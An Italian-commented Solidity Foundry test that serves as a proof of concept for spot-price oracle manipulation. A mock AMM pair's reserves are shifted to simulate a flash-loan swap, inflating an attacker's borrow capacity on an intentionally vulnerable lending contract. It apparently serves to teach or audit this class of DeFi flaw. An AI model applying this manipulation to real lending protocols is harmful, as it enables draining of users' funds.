// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// PoC di riferimento: manipolazione dell'oracolo di prezzo spot (SpotOracleLending).
// Dimostra come uno swap (qui simulato cambiando le reserve, come farebbe un flash
// loan) gonfia la capacità di prestito. In un lending reale = prestito non coperto.
// Esegui: forge test --match-path "examples/poc/OracleManipulation_PoC.t.sol" -vvv

import "forge-std/Test.sol";
import {SpotOracleLending, IPair} from "../vulnerable/SpotOracleLending.sol";

/// Pair AMM finto con reserve impostabili (simula l'effetto di un grande swap).
contract MockPair is IPair {
    uint112 private r0;
    uint112 private r1;
    function setReserves(uint112 _r0, uint112 _r1) external { r0 = _r0; r1 = _r1; }
    function getReserves() external view override returns (uint112, uint112, uint32) {
        return (r0, r1, 0);
    }
}

contract OracleManipulationPoC is Test {
    MockPair pair;
    SpotOracleLending lending;
    address attacker = makeAddr("attacker");

    function setUp() public {
        pair = new MockPair();
        pair.setReserves(1000e18, 1000e18);   // prezzo iniziale 1:1
        lending = new SpotOracleLending(IPair(address(pair)));
    }

    function test_exploit() public {
        vm.prank(attacker);
        lending.depositCollateral(100e18);

        vm.prank(attacker);
        uint256 borrowBefore = lending.borrow();     // ~100e18 al prezzo onesto

        // --- manipolazione: un grande swap sposta le reserve (come in un flash loan) ---
        pair.setReserves(1000e18, 100000e18);        // prezzo ora 100x

        vm.prank(attacker);
        uint256 borrowAfter = lending.borrow();      // ~10000e18 al prezzo gonfiato

        // INVARIANTE: la capacità di prestito è esplosa a parità di collaterale reale
        assertGt(borrowAfter, borrowBefore * 50, "manipolazione non efficace");
    }
}
